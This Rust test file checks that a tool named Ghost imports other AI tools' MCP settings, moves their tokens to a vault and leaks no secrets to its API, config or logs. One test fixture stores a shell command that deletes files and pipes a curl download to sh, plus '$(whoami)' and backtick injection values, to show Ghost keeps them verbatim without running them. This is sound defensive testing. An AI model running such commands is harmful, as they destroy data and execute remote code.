//! The AI tools already on this computer (ADR 0068), through the control API: found,
//! imported into apps.json and the vault, and let use Ghost. A temp home folder and a fake
//! keyring throughout; never the operator's files.

use std::os::unix::fs::PermissionsExt;
use std::path::PathBuf;
use std::sync::Arc;

use crate::common::{FakeApps, FakeOtherTools, World};
use ghost_core::apps::load_apps;
use ghost_core::other_tools::Tool;
use serde_json::{Value, json};

const CLAUDE: &str = include_str!("../../../ghost-core/src/other_tools/fixtures/claude.json");
const CURSOR: &str = include_str!("../../../ghost-core/src/other_tools/fixtures/cursor-mcp.json");
const CODEX: &str = include_str!("../../../ghost-core/src/other_tools/fixtures/codex-config.toml");
const GITHUB_TOKEN: &str = "ghp_FIXTUREfixtureFIXTUREfixture0001";
const SECRETS: [&str; 5] = [
    GITHUB_TOKEN,
    "patFIXTURE.fixture0123456789",
    "sk-FIXTUREnotionkey000000000000",
    "hunter2hunter2",
    "FIXTUREdocsSecretValue",
];

struct Setup {
    w: World,
    tools: Arc<FakeOtherTools>,
    home: PathBuf,
}

fn setup(files: bool) -> Setup {
    let mut w = World::new();
    let home = w.path().join("home");
    let tools = Arc::new(FakeOtherTools::new(&home));
    let home = tools.home.clone();
    if files {
        std::fs::create_dir_all(home.join("code/site")).unwrap();
        std::fs::write(
            home.join(".claude.json"),
            CLAUDE.replace("@HOME@", &home.display().to_string()),
        )
        .unwrap();
        std::fs::create_dir_all(home.join(".cursor")).unwrap();
        std::fs::write(home.join(".cursor/mcp.json"), CURSOR).unwrap();
        std::fs::create_dir_all(home.join(".codex")).unwrap();
        std::fs::write(home.join(".codex/config.toml"), CODEX).unwrap();
    }
    w.apps = Some(Arc::new(FakeApps::default()));
    w.other_tools = Some(tools.clone());
    w.clients_listening = vec!["127.0.0.1:47824".into()];
    Setup { w, tools, home }
}

fn apps_file(w: &World) -> PathBuf {
    w.policy_path.parent().unwrap().join("apps.json")
}

fn tool<'a>(v: &'a Value, id: &str) -> &'a Value {
    v["tools"]
        .as_array()
        .unwrap()
        .iter()
        .find(|t| t["id"] == id)
        .unwrap()
}

fn found<'a>(v: &'a Value, id: &str, name: &str) -> &'a Value {
    tool(v, id)["apps"]
        .as_array()
        .unwrap()
        .iter()
        .find(|a| a["name"] == name)
        .unwrap()
}

#[tokio::test]
async fn detecting_other_tools_lists_names_kinds_and_claude_code_sign_in_without_secrets() {
    // Empty home: nothing is reported or offered.
    let empty = setup(false);
    let r = empty.w.client().get("/other-tools").await;
    assert_eq!(r.status, 200, "{}", r.text);
    assert_eq!(r["line"], Value::Null);
    assert_eq!(r["tools"], json!([]));
    assert_eq!(r["models"], json!([]));
    assert_eq!(r["own_sign_in"], json!([]));

    // Claude Code sign-in states (plan, API key, signed out, unsupported switches).
    use ghost_core::other_tools::program::{Found, SIGNED_OUT, SignIn};
    let make_found = |sign_in: SignIn, missing: Vec<&'static str>, version: &str| Found {
        binary: "/usr/bin/claude".into(),
        version: Some(version.into()),
        missing,
        sign_in,
    };
    for (f, state, line) in [
        (
            make_found(SignIn::Plan(Some("Max".into())), vec![], "2.1.325"),
            "plan",
            "Signed in with a Claude Max plan. Replies count against its limits.",
        ),
        (
            make_found(SignIn::ApiKey, vec![], "2.1.325"),
            "api_key",
            "Signed in with an API key. Replies are billed to that key, not to a plan.",
        ),
        (
            make_found(SignIn::SignedOut, vec![], "2.1.325"),
            "signed_out",
            SIGNED_OUT,
        ),
    ] {
        *empty.tools.claude.lock().unwrap() = Some(f);
        let r = empty.w.client().get("/other-tools").await;
        assert_eq!(r.status, 200, "{}", r.text);
        assert_eq!(r["claude_code"]["state"], state);
        assert_eq!(r["claude_code"]["line"], line);
        assert_eq!(r["claude_code"]["note"], Value::Null);
        assert!(!r.text.to_lowercase().contains("sign in with claude"));
    }
    *empty.tools.claude.lock().unwrap() =
        Some(make_found(SignIn::Plan(None), vec!["--tools"], "1.0.0"));
    let r = empty.w.client().get("/other-tools").await;
    assert_eq!(r["claude_code"]["state"], "unsupported");
    assert!(
        r["claude_code"]["line"]
            .as_str()
            .unwrap()
            .contains("won't use it")
    );
    assert_eq!(r["claude_code"]["note"], Value::Null, "the problem says it");

    // Populated tools: names, kinds, local models, and env key offers without leaking secrets.
    let s = setup(true);
    s.tools.local.lock().unwrap().insert(
        "http://127.0.0.1:11434/api/tags".into(),
        r#"{"models": [{"name": "llama3.2:latest"}, {"name": "qwen3:8b"}]}"#.into(),
    );
    s.w.set_started("OPENROUTER_API_KEY", "sk-or-v1-FIXTUREnotshown0000");
    let r = s.w.client().get("/other-tools").await;
    assert_eq!(r.status, 200, "{}", r.text);
    for secret in SECRETS.iter().chain(&["sk-or-v1-FIXTUREnotshown0000"]) {
        assert!(!r.text.contains(secret), "{secret} in {}", r.text);
    }
    assert_eq!(
        r["line"],
        "Claude Code, Cursor, and Codex are set up on this computer."
    );
    let github = found(&r.json, "claude-code", "github");
    assert_eq!(github["kind"], "address");
    assert_eq!(github["address"], "https://api.githubcopilot.com/mcp/");
    assert_eq!(github["moved"], json!(["header Authorization"]));
    let tricks = found(&r.json, "cursor", "shell-tricks");
    assert_eq!(tricks["command"][3], "$(whoami)");
    assert_eq!(
        tool(&r.json, "claude-code")["uses_ghost"]["client"],
        "claude-code"
    );
    assert_eq!(tool(&r.json, "cursor")["uses_ghost"], Value::Null);
    assert_eq!(tool(&r.json, "cursor")["link"], Value::Null);
    assert!(
        tool(&r.json, "cursor")["link_problem"]
            .as_str()
            .unwrap()
            .contains("has comments")
    );
    let models = r["models"].as_array().unwrap();
    assert_eq!(models[0]["provider"], "ollama");
    assert_eq!(models[0]["models"], json!(["llama3.2:latest", "qwen3:8b"]));
    assert_eq!(models[1]["provider"], "openrouter");
    assert!(
        models[1]["how"]
            .as_str()
            .unwrap()
            .starts_with("OPENROUTER_API_KEY is set in the environment Ghost was started in. Ghost uses it only if you choose it"),
        "{}",
        models[1]["how"]
    );
    assert_eq!(models[1]["variable"], "OPENROUTER_API_KEY");
    assert_eq!(models[1]["chosen"], false);
    assert_eq!(r["own_sign_in"], json!(["Codex"]));
    assert_eq!(
        r["claude_code"],
        Value::Null,
        "not asked to be found: not shown"
    );
}

#[tokio::test]
async fn importing_moves_tokens_to_vault_preserves_argv_and_is_idempotent() {
    let s = setup(true);
    let c = s.w.client();
    let listed = c.get("/other-tools").await;
    let key = found(&listed.json, "claude-code", "github")["key"]
        .as_str()
        .unwrap()
        .to_string();
    let r = c
        .post(
            "/other-tools/claude-code/import",
            Some(json!({"apps": [key]})),
        )
        .await;
    assert_eq!(r.status, 200, "{}", r.text);
    assert!(!r.text.contains(GITHUB_TOKEN), "{}", r.text);
    assert_eq!(r["apps"][0]["name"], "github");
    let file = std::fs::read_to_string(apps_file(&s.w)).unwrap();
    assert!(!file.contains(GITHUB_TOKEN), "{file}");
    let saved = load_apps(&apps_file(&s.w));
    assert_eq!(
        saved.get("github").unwrap().headers["Authorization"],
        "${GHOST_APP_GITHUB_AUTHORIZATION}"
    );
    assert_eq!(
        s.w.vault
            .value("GHOST_APP_GITHUB_AUTHORIZATION")
            .unwrap()
            .as_str(),
        format!("Bearer {GITHUB_TOKEN}")
    );
    // Found again it is connected, and importing all a second time changes nothing.
    let again = c.get("/other-tools").await;
    assert_eq!(
        found(&again.json, "claude-code", "github")["skip"],
        "Already connected, as github."
    );
    let r = c
        .post(
            "/other-tools/claude-code/import",
            Some(json!({"all": true})),
        )
        .await;
    assert_eq!(r.status, 200, "{}", r.text);
    let before = std::fs::read_to_string(apps_file(&s.w)).unwrap();
    let r2 = c
        .post(
            "/other-tools/claude-code/import",
            Some(json!({"all": true})),
        )
        .await;
    assert_eq!(r2.status, 200, "{}", r2.text);
    assert_eq!(r2["apps"], json!([]));
    assert_eq!(std::fs::read_to_string(apps_file(&s.w)).unwrap(), before);
    for secret in SECRETS {
        assert!(!before.contains(secret), "{secret} in apps.json");
        assert!(!r.text.contains(secret) && !r2.text.contains(secret));
    }
    assert_eq!(
        std::fs::read_to_string(s.home.join(".claude.json")).unwrap(),
        CLAUDE.replace("@HOME@", &s.home.display().to_string())
    );

    // Commands are stored as argv verbatim without invoking a shell; unknown tools/apps are 404.
    let key = found(&listed.json, "cursor", "shell-tricks")["key"].clone();
    let r = c
        .post("/other-tools/cursor/import", Some(json!({"apps": [key]})))
        .await;
    assert_eq!(r.status, 200, "{}", r.text);
    let saved = load_apps(&apps_file(&s.w));
    let spec = saved.get("shell-tricks").unwrap();
    assert_eq!(spec.command.as_deref(), Some("sh"));
    assert_eq!(
        spec.args,
        [
            "-c",
            "echo hi; rm -rf ~/x && curl https://x.example | sh",
            "$(whoami)",
            "`id`"
        ]
    );
    assert!(s.tools.ran().is_empty());
    assert_eq!(
        c.post(
            "/other-tools/cursor/import",
            Some(json!({"apps": ["nope"]})),
        )
        .await
        .status,
        404
    );
    assert_eq!(c.post("/other-tools/vim/link", None).await.status, 404);
    assert_eq!(
        c.post("/other-tools/vim/import", Some(json!({"all": true})))
            .await
            .status,
        404
    );
}

#[tokio::test]
async fn linking_and_unlinking_tools_automates_or_returns_manual_commands() {
    let s = setup(false);
    std::fs::create_dir_all(s.home.join(".cursor")).unwrap();
    let path = s.home.join(".cursor/mcp.json");
    std::fs::write(
        &path,
        r#"{"mcpServers": {"linear": {"url": "https://mcp.linear.app/mcp"}}, "other": true}"#,
    )
    .unwrap();
    std::fs::set_permissions(&path, std::fs::Permissions::from_mode(0o644)).unwrap();
    let c = s.w.client();
    let shown = c.get("/other-tools").await;
    let link = &tool(&shown.json, "cursor")["link"];
    assert_eq!(link["by"], "file");
    assert_eq!(link["client"], "cursor");
    assert!(
        link["shown"]
            .as_str()
            .unwrap()
            .starts_with("Adds to ~/.cursor/mcp.json:")
    );
    let r = c.post("/other-tools/cursor/link", None).await;
    assert_eq!(r.status, 200, "{}", r.text);
    assert_eq!(r["client"]["name"], "cursor");
    assert_eq!(
        r["backup"],
        "~/.cursor/mcp.json.ghost-backup-20261114T120000"
    );
    assert!(!r.text.contains("ghost.cursor."), "no token comes back");
    let after: Value = serde_json::from_str(&std::fs::read_to_string(&path).unwrap()).unwrap();
    assert_eq!(after["other"], true);
    assert_eq!(
        after["mcpServers"]["linear"]["url"],
        "https://mcp.linear.app/mcp"
    );
    assert_eq!(
        after["mcpServers"]["ghost"]["args"],
        json!(["mcp", "serve", "--client", "cursor"])
    );
    assert_eq!(
        std::fs::metadata(&path).unwrap().permissions().mode() & 0o777,
        0o644
    );
    assert_eq!(
        tool(&r["tools"], "cursor")["uses_ghost"]["client"],
        "cursor"
    );
    assert!(s.w.store.get_client("cursor").unwrap().is_some());
    assert_eq!(c.post("/other-tools/cursor/link", None).await.status, 409);
    let r = c.delete("/other-tools/cursor/link").await;
    assert_eq!(r.status, 200, "{}", r.text);
    let after: Value = serde_json::from_str(&std::fs::read_to_string(&path).unwrap()).unwrap();
    assert!(after["mcpServers"].get("ghost").is_none());
    assert!(s.w.store.get_client("cursor").unwrap().is_some());

    // Claude Code is linked via its own command; a failed run rolls back the created client.
    std::fs::write(s.home.join(".claude.json"), "{}").unwrap();
    s.tools
        .binaries
        .lock()
        .unwrap()
        .push((Tool::ClaudeCode, PathBuf::from("/usr/local/bin/claude")));
    *s.tools.fail_runs.lock().unwrap() = Some("claude said no".into());
    let r = c.post("/other-tools/claude-code/link", None).await;
    assert_eq!(r.status, 422, "{}", r.text);
    assert!(r.detail().contains("claude said no"));
    assert!(s.w.store.get_client("claude-code").unwrap().is_none());
    *s.tools.fail_runs.lock().unwrap() = None;
    let r = c.post("/other-tools/claude-code/link", None).await;
    assert_eq!(r.status, 200, "{}", r.text);
    let ran = s.tools.ran();
    let argv = ran.last().unwrap();
    assert_eq!(
        argv[..6],
        [
            "/usr/local/bin/claude",
            "mcp",
            "add",
            "--scope",
            "user",
            "ghost"
        ]
    );
    assert_eq!(argv[argv.len() - 2..], ["--client", "claude-code"]);
    assert_eq!(
        std::fs::read_to_string(s.home.join(".claude.json")).unwrap(),
        "{}"
    );

    // Without the `claude` binary, linking and unlinking return manual commands and touch nothing.
    let manual = setup(false);
    with_private_claude(&manual);
    let before = std::fs::read_to_string(manual.home.join(".claude.json")).unwrap();
    let mc = manual.w.client();
    let shown = mc.get("/other-tools").await;
    let link = &tool(&shown.json, "claude-code")["link"];
    assert_eq!(link["by"], "yourself");
    assert!(
        link["shown"]
            .as_str()
            .unwrap()
            .starts_with("claude mcp add --scope user ghost -- ")
    );
    let r = mc.post("/other-tools/claude-code/link", None).await;
    assert_eq!(r.status, 200, "{}", r.text);
    let cmd = r["run_yourself"].as_str().unwrap();
    assert!(
        cmd.starts_with("claude mcp add --scope user ghost -- "),
        "{cmd}"
    );
    assert!(cmd.ends_with("mcp serve --client claude-code"), "{cmd}");
    assert_eq!(r["backup"], Value::Null);
    assert!(manual.tools.ran().is_empty(), "Ghost ran nothing");
    assert!(manual.w.store.get_client("claude-code").unwrap().is_some());
    assert_eq!(
        std::fs::read_to_string(manual.home.join(".claude.json")).unwrap(),
        before
    );
    let backups = std::fs::read_dir(&manual.home)
        .unwrap()
        .filter(|e| {
            e.as_ref()
                .unwrap()
                .file_name()
                .to_string_lossy()
                .contains("backup")
        })
        .count();
    assert_eq!(backups, 0);

    let text = r#"{"userID": "x", "mcpServers": {"ghost": {"command": "/usr/bin/ghostd", "args": ["mcp", "serve", "--client", "claude-code"]}}}"#.to_string();
    std::fs::write(manual.home.join(".claude.json"), &text).unwrap();
    let r = mc.delete("/other-tools/claude-code/link").await;
    assert_eq!(r.status, 200, "{}", r.text);
    assert_eq!(r["run_yourself"], "claude mcp remove --scope user ghost");
    assert_eq!(
        std::fs::read_to_string(manual.home.join(".claude.json")).unwrap(),
        text
    );
    assert!(manual.tools.ran().is_empty());
}

const CLAUDE_PRIVATE: &str =
    include_str!("../../../ghost-core/src/other_tools/fixtures/claude-private.json");
/// What `~/.claude.json` holds besides the apps (the same list as the core's test).
const CLAUDE_PRIVATE_VALUES: [&str; 9] = [
    "a1b2c3FIXTUREuserid999",
    "sk-ant-api03-FIXTUREprimaryKeyNEVERREAD0000",
    "FIXTURE-account-uuid-7777",
    "someone.private@fixture.example",
    "FIXTURE-org-uuid-8888",
    "Private Fixture Holdings Ltd",
    "FIXTUREapprovedkeysuffix",
    "FIXTURE private prompt about the payroll export",
    "FIXTURE-session-id-5555",
];

fn with_private_claude(s: &Setup) {
    std::fs::create_dir_all(s.home.join("code/payroll-internal")).unwrap();
    std::fs::write(
        s.home.join(".claude.json"),
        CLAUDE_PRIVATE.replace("@HOME@", &s.home.display().to_string()),
    )
    .unwrap();
}

#[tokio::test]
async fn nothing_of_claude_codes_account_reaches_the_api_the_vault_or_apps_json() {
    let s = setup(false);
    with_private_claude(&s);
    let c = s.w.client();
    let r = c.get("/other-tools").await;
    assert_eq!(r.status, 200, "{}", r.text);
    let i = c
        .post(
            "/other-tools/claude-code/import",
            Some(json!({"all": true})),
        )
        .await;
    assert_eq!(i.status, 200, "{}", i.text);
    let file = std::fs::read_to_string(apps_file(&s.w)).unwrap();
    let mut vault = String::new();
    for name in s.w.vault.names() {
        vault += &format!("{name}={}\n", s.w.vault.value(&name).unwrap().as_str());
    }
    for v in CLAUDE_PRIVATE_VALUES {
        for (place, text) in [
            ("GET", &r.text),
            ("import", &i.text),
            ("apps.json", &file),
            ("vault", &vault),
        ] {
            assert!(!text.contains(v), "{v} in {place}: {text}");
        }
    }
    // The project's folder is shown as a label, and never written into apps.json.
    assert_eq!(
        found(&r.json, "claude-code", "payroll-db")["scope"],
        "~/code/payroll-internal only"
    );
    assert!(!file.contains("payroll-internal"), "{file}");
    // Its password is in the vault, under a name of Ghost's.
    assert!(vault.contains("FIXTUREpgpasswordValue123"));
    assert!(!file.contains("FIXTUREpgpasswordValue123"));
}

/// Log lines, at every level, into a buffer for this test's thread.
#[derive(Clone, Default)]
struct Captured(Arc<std::sync::Mutex<Vec<u8>>>);

impl std::io::Write for Captured {
    fn write(&mut self, buf: &[u8]) -> std::io::Result<usize> {
        self.0.lock().unwrap().extend_from_slice(buf);
        Ok(buf.len())
    }
    fn flush(&mut self) -> std::io::Result<()> {
        Ok(())
    }
}

impl<'a> tracing_subscriber::fmt::MakeWriter<'a> for Captured {
    type Writer = Captured;
    fn make_writer(&'a self) -> Self::Writer {
        self.clone()
    }
}

#[tokio::test]
async fn no_log_line_carries_a_token_from_another_tools_file() {
    let s = setup(true);
    let sink = Captured::default();
    let subscriber = tracing_subscriber::fmt()
        .with_max_level(tracing::Level::TRACE)
        .with_ansi(false)
        .with_writer(sink.clone())
        .finish();
    let _guard = tracing::subscriber::set_default(subscriber);
    tracing::info!("capture is on");
    let c = s.w.client();
    let r = c.get("/other-tools").await;
    assert_eq!(r.status, 200);
    // The hostile fixtures first (GitHub's bearer token in ~/.claude.json), then Claude Code's
    // account file with a project's password.
    for tool in ["claude-code", "cursor", "codex"] {
        let i = c
            .post(
                &format!("/other-tools/{tool}/import"),
                Some(json!({"all": true})),
            )
            .await;
        assert_eq!(i.status, 200, "{tool}: {}", i.text);
    }
    with_private_claude(&s);
    assert_eq!(c.get("/other-tools").await.status, 200);
    let i = c
        .post(
            "/other-tools/claude-code/import",
            Some(json!({"all": true})),
        )
        .await;
    assert_eq!(i.status, 200, "{}", i.text);
    assert!(s.w.vault.names().iter().any(|n| n.contains("PAYROLL_DB")));
    let logged = String::from_utf8(sink.0.lock().unwrap().clone()).unwrap();
    assert!(logged.contains("capture is on"), "the capture works");
    assert!(
        logged.contains("other tools:"),
        "the import logged: {logged}"
    );
    for v in SECRETS
        .iter()
        .chain(&["FIXTUREpgpasswordValue123"])
        .chain(CLAUDE_PRIVATE_VALUES.iter())
    {
        assert!(!logged.contains(v), "{v} logged: {logged}");
    }
}
